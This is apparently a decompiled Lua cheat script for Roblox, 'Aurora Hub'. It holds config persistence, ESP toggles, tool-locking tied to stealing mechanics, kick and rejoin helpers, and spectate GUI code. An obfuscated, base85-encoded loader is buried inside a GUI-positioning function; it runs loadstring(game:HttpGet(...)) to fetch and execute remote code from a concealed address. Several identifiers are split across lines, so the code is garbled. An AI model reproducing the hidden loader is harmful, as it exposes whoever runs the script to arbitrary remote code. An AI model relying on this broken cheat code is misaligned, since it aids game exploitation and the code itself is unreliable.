-- Aurora Hub
local PROTO = {}
PROTO[48] = function(t, t, t, t, t, t)
return function(t, t, t)
  return function()
   local t = getgenv and getgenv() or _G
   local _ = t.AuroraRuntime
   if _ then
    if _.stop then
     pcall(_.stop)
    end
   end
   _ = _G._FH_TEARDOWN
   if type(_) == "table" then
    for w, w in ipairs(_) do
     pcall(w)
    end
    table.clear(_)
   end
   _G._FH_TEARDOWN = {}
   local _ = { alive = true, connections = {}, cleanups = {}, semiAutomationPaused = false }
   _.connect = function(w, f)
    local C = w:Connect(function(...)
     if not _.alive then
      return
     end
     return f(...)
    end)
    _.connections[#_.connections + 1] = C
    return C
   end
   _.stop = function()
    if not _.alive then
     return
    end
    _.alive = false
    local w = {
     "AuroraChamsStop",
     "AuroraQuietAudioStop",
     "AuroraOrangeShoesStop",
     "AuroraAntiEffectsStop",
     "AuroraTurretsStop",
     "AuroraAntiWebStop",
     "AuroraStretchStop",
     "AuroraBoundsStop",
     "AuroraSoundsStop",
     "AuroraDefenseStop",
    }
    for f, C in ipairs(w) do
     f = t[C] or _G[C]
     if type(f) == "function" then
      pcall(f)
     end
    end
    for w = #_.cleanups, 1, -1 do
     pcall(_.cleanups[w])
    end
    table.clear(_.cleanups)
    for w, w in ipairs(_.connections) do
     pcall(function()
      w:Disconnect()
     end)
    end
    table.clear(_.connections)
   end
   t.AuroraRuntime = _
   return _
  end
end
end
PROTO[1483] = function(t, t, t, t, t)
return function(t, _)
  local _ = t[1]
  return function()
   local t = { status = "Loading settings\226\128\166" }
   local w = game:GetService("HttpService")
   local f = game:GetService("Players").LocalPlayer
   local C = "AuroraHub_Settings_" .. tostring(f.UserId) .. ".json"
   local R = "AuroraHub/Configs/" .. tostring(f.UserId) .. ".json"
   t.filename = "AuroraHub/Configs/shared.json"
   if _G.AuroraConfigService then
    if _G.AuroraConfigService.save then
     pcall(_G.AuroraConfigService.save)
    end
   end
   local E, S, H, l, X, i = {}, false, false, 0, false
   local function J(P)
    local g, I = pcall(function()
     return w:JSONDecode(P)
    end)
    if g then
     if type(I) ~= "table" then
      return nil
     end
    else
     return nil
    end
    if I.schema == 1 then
     if type(I.settings) == "table" then
      return I.settings
     end
    end
    return I
   end
   local function P()
    if type(makefolder) ~= "function" then
     t.status = "Cannot create config folder: executor needs makefolder/isfolder support."
     return false
    elseif type(isfolder) ~= "function" then
     t.status = "Cannot create config folder: executor needs makefolder/isfolder support."
     return false
    end
    local g, I = pcall(function()
     local U = { "AuroraHub", "AuroraHub/Configs" }
     for T, T in ipairs(U) do
      if not (isfolder(T)) then
       makefolder(T)
      end
      assert(isfolder(T), "Folder was not created: " .. T)
     end
    end)
    if not g then
     t.status = "Config folder failed: " .. tostring(I)
    end
    return g
   end
   local function g()
    if type(readfile) ~= "function" then
     t.status = "Saving unavailable: executor needs readfile/writefile support."
     return nil
    elseif type(writefile) ~= "function" then
     t.status = "Saving unavailable: executor needs readfile/writefile support."
     return nil
    end
    if not (P()) then
     return nil
    end
    local I = { "AuroraHub/Configs/shared.json", "AuroraHub/Configs/shared.json.backup", R, C }
    for C, R in ipairs(I) do
     local I, U = pcall(readfile, R)
     C = I and J(U) or nil
     if C then
      t.status = R == "AuroraHub/Configs/shared.json"
        and "Shared settings loaded \194\183 autosave on"
       or "Recovered settings \194\183 migrating to shared profile"
      return C
     end
    end
    t.status = "New shared profile \194\183 autosave ready"
    return nil
   end
   local C = g() or {}
   t.get = function(R, I)
    local U = C[R]
    if U == nil then
     return I
    end
    return U
   end
   t.getAll = function()
    local R = C
    return R
   end
   t.toString = function()
    local R, I = pcall(function()
     local U = C
     return w:JSONEncode(U)
    end)
    return R and I or "{}"
   end
   t.save = function()
    if X then
     return false
    elseif not S then
     return false
    end
    if type(writefile) ~= "function" then
     return false
    elseif type(readfile) ~= "function" then
     return false
    end
    if not (P()) then
     return false
    end
    local R, P = pcall(function()
     local I, U, T =
      w:JSONEncode({ schema = 1, settings = C }), pcall(readfile, "AuroraHub/Configs/shared.json")
     if U then
      if J(T) then
       writefile("AuroraHub/Configs/shared.json.backup", T)
      end
     end
     writefile("AuroraHub/Configs/shared.json", I)
     local q, b = pcall(readfile, "AuroraHub/Configs/shared.json")
     assert(q and b == I, "Config write could not be verified")
     if U then
      if not (J(T)) then
       writefile("AuroraHub/Configs/shared.json.backup", I)
      end
     else
      writefile("AuroraHub/Configs/shared.json.backup", I)
     end
    end)
    t.status = R and "Settings saved \194\183 autosave on" or "Save failed: " .. tostring(P)
    if R then
     local P, I = pcall(function()
      local U = C
      return w:JSONEncode(U)
     end)
     if P then
      i = I
     end
    end
    return R
   end
   local function R()
    if S then
     if H then
      return
     elseif X then
      return
     end
    else
     return
    end
    l += 1
    local P = l
    task.delay(0.3, function()
     if _.alive then
      if l == P then
       if _G.AuroraConfigService == t then
        t.save()
       end
      end
     end
    end)
   end
   task.spawn(function()
    while _.alive do
     task.wait(3)
     if _G.AuroraConfigService ~= t then
      return
     end
     if S then
      if not X then
       if not H then
        local l, P = pcall(function()
         local I = C
         return w:JSONEncode(I)
        end)
        if l then
         if P ~= i then
          if t.save() then
           i = P
          end
         end
        end
       end
      end
     end
    end
   end)
   t.set = function(w, l)
    if H then
     return
    end
    if not S then
     if C[w] ~= nil then
      return
     end
    end
    C[w] = l
    R()
   end
   t.bind = function(w, l, i, P)
    E[#E + 1] = { key = w, default = l, setter = i, stage = P or 20, order = #E + 1 }
   end
   t.apply = function()
    H = true
    table.sort(E, function(w, l)
     if w.stage == l.stage then
      return w.order < l.order
     end
     return w.stage < l.stage
    end)
    local w = os.clock()
    for l, l in ipairs(E) do
     pcall(l.setter, t.get(l.key, l.default))
     if os.clock() - w > 0.004 then
      task.wait()
      w = os.clock()
     else
     end
    end
    H = false
   end
   t.load = function()
    local w = g()
    if not w then
     return false
    end
    X, C = false, w
    t.apply()
    return true
   end
   t.loadFromString = function(w)
    local E = J(w)
    if not E then
     t.status = "Import failed: invalid config JSON"
     return false
    end
    C, X = E, false
    t.apply()
    R()
    return true
   end
   t.reset = function()
    C, X = {}, false
    t.apply()
    R()
   end
   t.finish = function()
    S = true
    t.apply()
    R()
   end
   t.isApplying = function()
    local w = H
    return w
   end
   _G.AuroraConfigService = t
   _.cleanups[#_.cleanups + 1] = function()
    t.save()
   end
   _.connect(f.OnTeleport, function()
    if _G.AuroraConfigService == t then
     t.save()
    end
   end)
   _.connect(game:GetService("Players").PlayerRemoving, function(_)
    if _ == f then
     if _G.AuroraConfigService == t then
      t.save()
     end
    end
   end)
   return t
  end
end
end
PROTO[582] = function(t, t, t, t)
return function(t)
  local _ = t[1]
  return function(t, w)
   if not t.Parent then
    return
   end
   local f = t.Parent
   local C = f.AbsoluteSize
   if C.X < 1 then
    return
   elseif C.Y < 1 then
    return
   end
   local R = t.AbsoluteSize
   local E = math.min(1, math.max(1, C.X - 8) / math.max(1, R.X), math.max(1, C.Y - 8) / math.max(1, R.Y))
   if E < 0.999 then
    local S = t:FindFirstChildOfClass("UIScale") or Instance.new("UIScale", t)
    S.Scale = S.Scale * E
    R *= E
   else
   end
   local S, H, l, X, i = f.AbsolutePosition, t.Position, f, 1, 1
   while l and (l:IsA("GuiObject")) do
    E = l:FindFirstChildOfClass("UIScale")
    if E then
     X, i = X * E.Scale, i * E.Scale
    else
    end
    l = l.Parent
   end
   w = w or H
   E, f =
    t.AbsolutePosition.X - S.X + (w.X.Scale - H.X.Scale) * C.X + (w.X.Offset - H.X.Offset) * X,
    t.AbsolutePosition.Y - S.Y + (w.Y.Scale - H.Y.Scale) * C.Y + (w.Y.Offset - H.Y.Offset) * i
   H, S = math.clamp(E, 4, math.max(4, C.X - R.X - 4)) - E, math.clamp(f, 4, math.max(4, C.Y - R.Y - 4)) - f
local P={"@o"3WDC8sdR-Bd4R:]qWiPj^^:o;h^h4kM4OPggRYS/QZ","@%NJ*Xfu%(","@D\"DLDDl1oI^M<W:m%!Ea^f](2C5j&;0T$\'j\\-bs6"}local function W(W)return P[W-59150]end for W,m in ipairs({{1,3};{1,2},{3;3}})do while m[1]<m[2]do P[m[1]],P[m[2]],m[1],m[2]=P[m[2]],P[m[1]],m[1]+1,m[2]-1 end end do local W=P local m=table.insert local i={["1"]=56;H=9,x=18,i=26;["0"]=41;D=16,["5"]=28,R=3;["+"]=61,F=40,["6"]=35;k=51;d=4;E=58;a=5,f=21,m=55;V=31;C=23,e=48,S=0;A=30;r=59;J=33,N=38,K=25,L=2;["9"]=12,t=47;w=13;y=37,z=19,["3"]=46,I=44,X=45;b=43;h=24;T=42,["2"]=17,["8"]=14;P=11;["/"]=10,q=63;G=50;B=39,O=6;l=53;Y=49,p=22;s=60,j=57,["4"]=27;v=52;M=1;u=54,U=34;c=20;n=8;W=7;Z=36,g=15;["7"]=32;Q=29,o=62}local G=string.sub local r={V=3,A=68,G=10,h=4,r=56,C=37,["#"]=84;B=72,K=77;N=64,["2"]=80;["8"]=2;S=14;Q=57,[""]=20;q=67,["+"]=0;["4"]=15,["."]=11,E=5,["("]=83,_=79;["/"]=78;["'"]=25;c=53,n=42;["0"]=17,k=21;R=12;["6"]=41;T=65,[")"]=55;["$"]=76;["\"]=27,J=36;["-"]=34,W=30,b=61;Z=28;["3"]=50,e=71;I=44,g=13,["="]=6,["5"]=58;i=22;["^"]=31,["&"]=40;["?"]=73;["%"]=26,["""]=48,[""]=63;[":"]=32,p=66;s=74,a=52,D=23,["!"]=60;P=35,m=39;Y=81;["@"]=59,f=24,["1"]=7,o=33;t=46;H=19,L=8;[","]=43;j=69,["["]=45;O=9;["7"]=62;M=51;["<"]=29;F=1,[";"]=75;[">"]=38;X=54,["9"]=47,["]"]=49;d=82,U=70;u=16,l=18}local u=math.floor local M=type local f=string.len local p=string.char local j=table.concat for P=1,#W,1 do local s=W[P]if M(s)=="string"then local M=G(s,1,1)if M=="z"then s=G(s,2)local r=f(s)local M={}local A=1 local S=0 local Z=0 while A<=r do local P=G(s,A,A)local W=i[P]if W then S=S+W(64^((3-Z)))Z=Z+1 if Z==4 then Z=0 local P=u(S/65536)local W=u((S%65536)/256)local i=S%256 m(M,p(P,W,i))S=0 end elseif P=="="then m(M,p(u(S/65536)))if A>=r or G(s,A+1,A+1)~="="then m(M,p(u((S%65536)/256)))end break end A=A+1 end W[P]=j(M)elseif M=="@"then s=G(s,2)local i=f(s)local M={}local A=1 while A<=i do local P=(i-A)+1 local W=P>=5 and 5 or P local f=0 local j=W>1 for P=0,4,1 do local m if P<W then local W=G(s,A+P,A+P)m=r[W]if not m then j=false break end else m=84 end f=f*85+m end if j then local P=u(f/16777216)%256 local i=u(f/65536)%256 local G=u(f/256)%256 local r=f%256 if W==5 then m(M,p(P,i,G,r))elseif W==4 then m(M,p(P,i,G))elseif W==3 then m(M,p(P,i))elseif W==2 then m(M,p(P))end end A=A+W end W[P]=j(M)end end end end;(getgenv())[W(59151)]=W(59152);(loadstring(game:HttpGet(W(59153))))()
   l = UDim2.new(w.X.Scale, w.X.Offset + H / X, w.Y.Scale, w.Y.Offset + S / i)
   if t.Position ~= l then
    t.Position = l
   end
   E = _.frames[t]
   if typeof(E) == "Instance" then
    if E.Parent then
     E.Position = l -
UDim2.fr
omOffset(2, 2)
    end
   end
  end
end
end
PROTO[12013] = function(t, t, t, t, t, t)
return function(t, _, _)
  local _ = t[1]
  local w = t[2]
  return function(t)
   _[5][_[4]] += t
   if _[5][_[4]] < 0.05 then
    return
   end
   _[5][_[4]] = 0
   local t, _ = pairs,
w.fr
ames
   for f in t(_) do
    if f.Parent then
     if f.Visible then
      w.place(f)
     end
    end
   end
  end
end
end
PROTO[6669] = function(t, t, t, t)
return function(t, _)
  local _ = t[1]
  return function(t, w)
   if t then
    if typeof(t) ~= "Instance" then
     local f = _[5][_[4]]
     return f
    end
   else
    local f = _[5][_[4]]
    return f
   end
   local _ = Instance.new("UICorner")
   _.CornerRadius = UDim.new(0, w or 8)
   _.Parent = t
   return _
  end
end
end
PROTO[1937] = function(t, t, t, t)
return function(t, _)
  local _ = t[1]
  return function(t, w, f, C, R, E)
   if t then
    if typeof(t) ~= "Instance" then
     local S = _[5][_[4]]
     return S
    end
   else
    local S = _[5][_[4]]
    return S
   end
   local _ = Instance.new("TextLabel")
   _.BackgroundTransparency = 1
   _.Text = w or ""
   _.TextSize = f or 12
   _.TextColor3 = C or Color3.new(1, 1, 1)
   _.Font = R or Enum.Font.GothamBold
   _.TextXAlignment = E or Enum.TextXAlignment.Left
   _.BorderSizePixel = 0
   _.Parent = t
   return _
  end
end
end
PROTO[11784] = function(t, t, t, t, t, t, t)
return function(t, _, _)
  local _ = t[1]
  return function(t, w, f, C)
   if t then
    if typeof(t) ~= "Instance" then
     local R = _[5][_[4]]
     return R
    end
   else
    local R = _[5][_[4]]
    return R
   end
   local _ = Instance.new("UIStroke")
   _.Color = w or Color3.new(1, 1, 1)
   _.Thickness = f or 1
   _.Transparency = C or 0
   _.Parent = t
   return _
  end
end
end
PROTO[6383] = function(t, t, t, t, t, t, t)
return function(t, _, _)
  local _ = t[1]
  local w = t[2]
  local f = t[3]
  return function()
   local t, C = _[w[5][w[4]]] or "Ragdoll Tech", ipairs
   for _, w in C(f) do
    if w then
     if w.Parent then
      _ = w:FindFirstChildWhichIsA("TextLabel")
      if _ then
       _.Text = t
      end
     end
    end
   end
  end
end
end
PROTO[117] = function(t, t, t, t)
return function(t)
  local _ = t[1]
  return function()
   local t = _()
   return t and (t:FindFirstChild("HumanoidRootPart"))
  end
end
end
PROTO[11] = function(t, t, t, t, t, t)
return function(t, _, _)
  local _ = t[1]
  return function()
   return _.Character
  end
end
end
PROTO[13130] = function(t, _, _, _, _, _)
return function(_, w)
  local w = _[1]
  local f = _[2]
  local C = _[3]
  return function()
   local _ = w or function(w)
    return w
   end
   local w = _(game:GetService("Players")).LocalPlayer
   if not w then
    return { set = function() end, setItem = function() end }
   end
   local _ = false
   local R, E = tostring(f.get("hide_gui_item", "Flying Carpet") or ""), {}
   local function S()
    local H = E
    for l, l in ipairs(H) do
     pcall(function()
      l:Disconnect()
     end)
    end
    E = {}
   end
   local function H()
    if R == "" then
     return false
    end
    local l = w.Character
    if not l then
     return false
    end
    local X, i = ipairs, t[18](l:GetChildren())
    for l, l in X(t:Fh(i)) do
     if l:IsA("Tool") then
      if l.Name:lower() == R:lower() then
       return true
      end
     end
    end
    return false
   end
   local l, X =
    {},
    { "FriendPanelESP", "TimerESP", "PlayerESP", "CloneESP", "MineESP", "BrainrotESP", "BaseXray", "DeliveryESP" }
   local function i(J)
    return _G["_FH_REG_" .. J]
   end
   local function J()
    local P = if _ then not H() else not _
    if _G._FH_GAMMA_GUI then
     _G._FH_GAMMA_GUI.Enabled = P
    end
    if _G._FH_ESP_GUI then
     _G._FH_ESP_GUI.Enabled = P
    end
    if _G.DatShawnSpamPanel then
     if _G.DatShawnSpamPanel.gui then
      pcall(function()
       _G.DatShawnSpamPanel.gui.Enabled = P
      end)
     end
    end
    if not P then
     for H, H in ipairs(X) do
      local P = i(H)
      if P and P.enabled then
       if not l[H] then
        l[H] = true
        pcall(function()
         P.set(false)
        end)
       end
      end
     end
    else
     for H, H in ipairs(X) do
      if l[H] then
       l[H] = nil
       local P = i(H)
       if P then
        pcall(function()
         P.set(true)
        end)
       end
      end
     end
    end
   end
   local function H(P)
    S()
    table.insert(
     E,
     C.connect(P.ChildAdded, function(S)
      if S:IsA("Tool") then
       task.wait()
       J()
      end
     end)
    )
    table.insert(
     E,
     C.connect(P.ChildRemoved, function(E)
      if E:IsA("Tool") then
       task.wait()
       J()
      end
     end)
    )
    task.wait(0.1)
    J()
   end
   if w.Character then
    H(w.Character)
   end
   if not _G._FH_HideGUI_charConn then
    _G._FH_HideGUI_charConn = C.connect(w.CharacterAdded, H)
   end
   local C = {
    set = function(E)
     _ = E
     J()
    end,
    setItem = function(E)
     R = tostring(E or ""):match("^%s*(.-)%s*$")
     f.set("hide_gui_item", R)
     J()
    end,
    getItem = function()
     local f = R
     return f
    end,
    isHidingMount = function()
     if not _ then
      return false
     end
     local f, E = ipairs, _FH_MOUNT_NAMES or {}
     for S, S in f(E) do
      if R:lower() == S:lower() then
       return true
      end
     end
     f = R:lower()
     return f == tostring(_FH_ActiveMount or ""):lower()
    end,
   }
   local function f()
    if not _ then
     if R == "" then
      _, R = true, "Bat"
     end
    end
    if R == "" then
     R = "Bat"
    end
    pcall(function()
     if _G._FH_BackpackLock then
      if _G._FH_BackpackLock.suspend then
       _G._FH_BackpackLock.suspend(3)
      end
     end
    end)
    local function _()
     local E, S = ipairs, { w.Character, (w:FindFirstChildOfClass("Backpack")) }
     for H, H in E(S) do
      if H then
       local E, S = ipairs, t[18](H:GetChildren())
       for J, J in E(t:Fh(S)) do
        if J:IsA("Tool") then
         if J.Name:lower() == R:lower() then
          return J, H
         end
        end
       end
      end
     end
     return nil
    end
    local function E()
     local S = w.Character
     if not S then
      return false
     end
     local H, J = ipairs, t[18](S:GetChildren())
     for S, S in H(t:Fh(J)) do
      if S:IsA("Tool") then
       if S.Name:lower() == R:lower() then
        return true
       end
      end
     end
     return false
    end
    for t = 1, 6, 1 do
     if E() then
      return
     end
     local t = w.Character
     local w = t and (t:FindFirstChildOfClass("Humanoid"))
     local R = _()
     if w and R then
      pcall(function()
       w:EquipTool(R)
      end)
      if not (E()) then
       pcall(function()
        R.Parent = t
       end)
      end
      if E() then
       return
      end
     end
     task.wait(0.05)
    end
   end
   C.hideNow = function()
    f()
    pcall(function()
     if _G._FH_GAMMA_GUI then
      _G._FH_GAMMA_GUI.Enabled = false
     end
    end)
    pcall(function()
     if _G._FH_ESP_GUI then
      _G._FH_ESP_GUI.Enabled = false
     end
    end)
    pcall(function()
     if _G.DatShawnSpamPanel then
      if _G.DatShawnSpamPanel.gui then
       _G.DatShawnSpamPanel.gui.Enabled = false
      end
     end
    end)
    for t, t in ipairs(X) do
     local _ = i(t)
     if _ and _.enabled then
      if not l[t] then
       l[t] = true
       pcall(function()
        _.set(false)
       end)
      end
     end
    end
   end
   _G._FH_HideOnEquip = C
   return C
  end
end
end
PROTO[10763] = function(t, _, _, _, _)
return function(_)
  local w = _[1]
  return function()
   local _, f = game:GetService("Players"), game:GetService("UserInputService")
   local C, R, E, S, H, l, X, i, J =
    _.LocalPlayer or _.PlayerAdded:Wait(), false, false, false, false, 0, false, 0
   local _, P, g, I, U, T =
    0, {}, {}, {}, { "Stealing", "steal", "stolen", "isStealing", "IsSteal", "issteal" }, {}
   local function q()
    for b, b in ipairs(U) do
     local U, v = pcall(function()
      return C:GetAttribute(b)
     end)
     if U then
      if v ~= nil then
       if v ~= false then
        if v ~= 0 then
         if not T[b] then
          T[b] = os.clock()
         end
         if os.clock() - T[b] < 20 then
          return true
         end
        else
         T[b] = nil
        end
       else
        T[b] = nil
       end
      else
       T[b] = nil
      end
     else
      T[b] = nil
     end
    end
    return false
   end
   local function U()
    local T = H or tick() < l
    return T
   end
   local function T(b)
    if S then
     return
    end
    local v = b and (b:FindFirstChildOfClass("Humanoid"))
    local e = C:FindFirstChildOfClass("Backpack")
    if not v or not e then
     return
    end
    if U() then
     return
    end
    if q() then
     return
    end
    if X then
     return
    elseif tick() < i then
     return
    end
    if _G._FH_STEAL_IN_PROGRESS then
     return
    end
    if _G._FH_CARPET_TP_ACTIVE then
     return
    end
    if J then
     if J.Parent ~= b then
      J = nil
     end
    end
    local U, q = ipairs, t[18](b:GetChildren())
    for D, D in U(t:Fh(q)) do
     if D:IsA("Tool") then
      if _FH_IsMountTool(D) then
       continue
      end
      if D == J then
       continue
      end
      pcall(function()
       D.Parent = e
      end)
     end
    end
    U = nil
    for t, t in ipairs(b:GetChildren()) do
     if t:IsA("Tool") then
      U = t
      break
     end
    end
    if U then
     if not (_FH_IsMountTool(U)) then
      if U ~= J then
       pcall(function()
        v:UnequipTools()
       end)
      end
     end
    end
   end
   local function t(U)
    if not U then
     return
    end
    J = U:FindFirstChildOfClass("Tool")
    task.delay(0.12, function()
     if E then
      T(U)
     end
    end)
    table.insert(
     g,
     w.connect(U.ChildAdded, function(q)
      if not E then
       return
      end
      if q:IsA("Tool") then
       if _FH_IsMountTool(q) then
        return
       end
      else
       return
      end
      J = q
     end)
    )
    table.insert(
     g,
     w.connect(U.ChildRemoved, function(U)
      if U == J then
       J = nil
      end
     end)
    )
   end
   local function U()
    E = false
    _ += 1
    local q = g
    for b, b in ipairs(q) do
     pcall(function()
      b:Disconnect()
     end)
    end
    g, J = {}, nil
   end
   local function g()
    if R then
     if E then
      return
     end
    else
     return
    end
    E = true
    local q = _
    J = nil
    local b = C.Character
    if b then
     t(b)
    end
    task.spawn(function()
     while true do
      local t = E and q == _
      if not t then
       break
      end
      if w.alive then
       if _G._FH_SHUTDOWN then
        break
       end
      else
       break
      end
      if not S then
       t = C.Character
       if t then
        pcall(T, t)
       end
      end
      task.wait(0.12)
     end
    end)
   end
   I.set = function(t)
    R = t and true or false
    _ += 1
    U()
    t = P
    for _, _ in ipairs(t) do
     pcall(function()
      _:Disconnect()
     end)
    end
    P = {}
    if not R then
     S = false
     return
    end
    table.insert(
     P,
     w.connect(C.CharacterRemoving, function()
      S = true
      U()
     end)
    )
    table.insert(
     P,
     w.connect(C.CharacterAdded, function(t)
      task.wait(0.5)
      S = false
      if R then
       task.spawn(g)
      end
     end)
    )
    if C.Character then
     task.spawn(g)
    end
    table.insert(
     P,
     w.connect(f.InputBegan, function(t, _)
      local f = t.KeyCode
      local R, S =
       f
        and (
         f.Value >= Enum.KeyCode.One.Value and f.Value <= Enum.KeyCode.Nine.Value
         or f == Enum.KeyCode.Zero
        ),
       t.UserInputType == Enum.UserInputType.MouseButton1
        or t.UserInputType == Enum.UserInputType.Touch
      if _ then
       if S then
       elseif R then
       else
        return
       end
      end
      if R or S then
       H = true
       l = tick() + 1.5
       task.delay(1.5, function()
        H = false
       end)
       task.delay(0.15, function()
        if not E then
         return
        end
        local t = C.Character
        if not t then
         return
        end
        if not (t:FindFirstChildOfClass("Humanoid")) then
         return
        end
        local _ = t:FindFirstChildOfClass("Tool")
        if _ then
         if _FH_IsMountTool(_) then
          if not _ then
           J = nil
          end
         else
          J = _
         end
        elseif _ then
        else
         J = nil
        end
       end)
      end
     end)
    )
   end
   I.engage = function()
    task.spawn(g)
   end
   I.retainTool = function(t)
    if t then
     if t:IsA("Tool") then
      if t.Parent == C.Character then
       J = t
      end
     end
    end
   end
   I.suspend = function(t)
    local _ = math.min(tonumber(t) or 5, 30)
    t = tick() + _
    if t > i then
     i = t
    end
   end
   I.unsuspend = function()
    X, i = false, 0
   end
   w.cleanups[#w.cleanups + 1] = function()
    I.set(false)
   end
   _G._FH_BackpackLock = I
   return I
  end
end
end
PROTO[12267] = function(t, t, t, t, t)
return function(t, _, _)
  local _ = t[1]
  local w = t[2]
  local f = t[3]
  return function()
   local t = {
    kick = function(C)
     local R = _.LocalPlayer
     local E = C or "Kicked by Faded Hub."
     if R then
      pcall(function()
       R:Kick(E)
      end)
     end
     task.spawn(function()
      pcall(function()
       game:Shutdown()
      end)
     end)
     task.spawn(function()
      pcall(function()
       game:GetService("TeleportService"):Teleport(0, R)
      end)
     end)
    end,
    rejoin = function()
     task.spawn(function()
      local C = _.LocalPlayer
      local R = C
      local E, S = game:GetService("TeleportService"), false
      pcall(function()
       local H = identifyexecutor and identifyexecutor()
        or getexecutorname and getexecutorname()
        or ""
       S = tostring(H):lower():find("volt") ~= nil
      end)
      if S then
       pcall(function()
        if _G._FH_HideOnEquip then
         if _G._FH_HideOnEquip.hideNow then
          _G._FH_HideOnEquip.hideNow()
         end
        end
       end)
       task.wait(0.2)
      end
      if R then
       pcall(function()
        R:Kick("Rejoining...")
       end)
      end
      pcall(function()
       E:Teleport(game.PlaceId, C)
      end)
     end)
    end,
    reset = function()
     w()
    end,
    resetBlast = function()
     f()
    end,
    ragdollSelf = function()
     local w = _.LocalPlayer
     if w and _G._FH_DirectFire then
      task.spawn(function()
       _G._FH_DirectFire(w, "ragdoll")
      end)
     end
    end,
   }
   return t
  end
end
end
PROTO[1488] = function(t, _, _, _, _)
return function(_, w)
  local w = _[1]
  local f = _[2]
  local C = _[3]
  return function()
   local _ = game:GetService("Players")
   local R = game:GetService("Workspace")
   local E = game:GetService("RunService")
   game:GetService("TweenService")
   local S, H, l, X, i, J, P, g, I, U, T, q = _.LocalPlayer, {}, false, 0, {}
   local function b()
    if w then
     local v = w:FindFirstChild("Aurora Hub")
     if v then
      if v:IsA("ScreenGui") then
       return v
      end
     end
    end
    local w = S:FindFirstChild("PlayerGui")
    if w then
     for v, v in ipairs(w:GetChildren()) do
      if v:IsA("ScreenGui") then
       if v.Name == "Aurora Hub" then
        return v
       end
      end
     end
    end
    return nil
   end
   local function w()
    if P then
     if P.Parent then
      return
     end
    end
    local v = b()
    if not v then
     return
    end
    local b = Instance.new("Frame")
    b.Name = "SpectateHUD"
    b.Size = UDim2.new(0, 420, 0, 64)
    b.Position = UDim2.new(0.5, -210, 1, -82)
    b.BackgroundColor3 =
Color3.fr
omRGB(4, 7, 16)
    b.BackgroundTransparency = 0.08
    b.BorderSizePixel = 0
    b.ZIndex = 120
    b.Visible = false
    b.Parent = v
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 12)
    v = Instance.new("UIStroke", b)
    v.Color =
Color3.fr
omRGB(50, 68, 119)
    v.Thickness = 1
    v.Transparency = 0.3
    v = Instance.new("TextLabel", b)
    v.Size = UDim2.new(1, 0, 0, 14)
    v.Position = UDim2.new(0, 0, 0, 3)
    v.BackgroundTransparency = 1
    v.Text = "SPECTATE"
    v.TextColor3 =
Color3.fr
omRGB(120, 150, 220)
    v.Font = Enum.Font.GothamBold
    v.TextSize = 10
    v.TextTransparency = 0.15
    v.ZIndex = 122
    local e = Instance.new("TextButton", b)
    e.Size = UDim2.new(0, 34, 0, 34)
    e.Position = UDim2.new(0, 4, 0.5, -13)
    e.BackgroundTransparency = 1
    e.Text = "\226\151\128"
    e.TextColor3 =
Color3.fr
omRGB(143, 170, 210)
    e.Font = Enum.Font.GothamBold
    e.TextSize = 16
    e.ZIndex = 122
    e.AutoButtonColor = false
    f.connect(e.MouseEnter, function()
     e.TextColor3 =
Color3.fr
omRGB(255, 255, 255)
    end)
    f.connect(e.MouseLeave, function()
     e.TextColor3 =
Color3.fr
omRGB(143, 170, 210)
    end)
    f.connect(e.Activated, function()
     H.prev()
    end)
    v = Instance.new("TextLabel", b)
    v.Size = UDim2.new(0, 70, 0, 12)
    v.Position = UDim2.new(0, 0, 0.5, 14)
    v.BackgroundTransparency = 1
    v.Text = ""
    v.TextColor3 =
Color3.fr
omRGB(90, 110, 150)
    v.Font = Enum.Font.Gotham
    v.TextSize = 9
    v.TextTruncate = Enum.TextTruncate.AtEnd
    v.TextXAlignment = Enum.TextXAlignment.Center
    v.ZIndex = 122
    local e = Instance.new("ImageLabel", b)
    e.Size = UDim2.new(0, 40, 0, 40)
    e.Position = UDim2.new(0.5, -110, 0.5, -18)
    e.BackgroundColor3 =
Color3.fr
omRGB(10, 15, 30)
    e.BorderSizePixel = 0
    e.ZIndex = 122
    e.Image = ""
    Instance.new("UICorner", e).CornerRadius = UDim.new(0, 6)
    local D = Instance.new("UIStroke", e)
    D.Color =
Color3.fr
omRGB(56, 123, 255)
    D.Thickness = 1
    D.Transparency = 0.4
    D = Instance.new("TextLabel", b)
    D.Size = UDim2.new(0, 130, 0, 18)
    D.Position = UDim2.new(0.5, -66, 0.5, -18)
    D.BackgroundTransparency = 1
    D.Text = ""
    D.TextColor3 =
Color3.fr
omRGB(238, 246, 255)
    D.Font = Enum.Font.GothamBold
    D.TextSize = 13
    D.TextTruncate = Enum.TextTruncate.AtEnd
    D.TextXAlignment = Enum.TextXAlignment.Left
    D.ZIndex = 122
    local n = Instance.new("TextLabel", b)
    n.Size = UDim2.new(0, 130, 0, 14)
    n.Position = UDim2.new(0.5, -66, 0.5, 2)
    n.BackgroundTransparency = 1
    n.Text = ""
    n.TextColor3 =
Color3.fr
omRGB(100, 130, 170)
    n.Font = Enum.Font.Gotham
    n.TextSize = 10
    n.TextXAlignment = Enum.TextXAlignment.Left
    n.ZIndex = 122
    local L = Instance.new("TextLabel", b)
    L.Size = UDim2.new(0, 70, 0, 12)
    L.Position = UDim2.new(1, -78, 0.5, 14)
    L.BackgroundTransparency = 1
    L.Text = ""
    L.TextColor3 =
Color3.fr
omRGB(90, 110, 150)
    L.Font = Enum.Font.Gotham
    L.TextSize = 9
    L.TextTruncate = Enum.TextTruncate.AtEnd
    L.TextXAlignment = Enum.TextXAlignment.Center
    L.ZIndex = 122
    local Z = Instance.new("TextButton", b)
    Z.Size = UDim2.new(0, 34, 0, 34)
    Z.Position = UDim2.new(1, -78, 0.5, -13)
    Z.BackgroundTransparency = 1
    Z.Text = "\226\150\182"
    Z.TextColor3 =
Color3.fr
omRGB(143, 170, 210)
    Z.Font = Enum.Font.GothamBold
    Z.TextSize = 16
    Z.ZIndex = 122
    Z.AutoButtonColor = false
    f.connect(Z.MouseEnter, function()
     Z.TextColor3 =
Color3.fr
omRGB(255, 255, 255)
    end)
    f.connect(Z.MouseLeave, function()
     Z.TextColor3 =
Color3.fr
omRGB(143, 170, 210)
    end)
    f.connect(Z.Activated, function()
     H.next()
    end)
    local Z = Instance.new("TextButton", b)
    Z.Size = UDim2.new(0, 34, 0, 34)
    Z.Position = UDim2.new(1, -38, 0.5, -13)
    Z.BackgroundTransparency = 1
    Z.Text = "\226\156\149"
    Z.TextColor3 =
Color3.fr
omRGB(120, 100, 130)
    Z.Font = Enum.Font.GothamBold
    Z.TextSize = 14
    Z.ZIndex = 122
    Z.AutoButtonColor = false
    f.connect(Z.MouseEnter, function()
     Z.TextColor3 =
Color3.fr
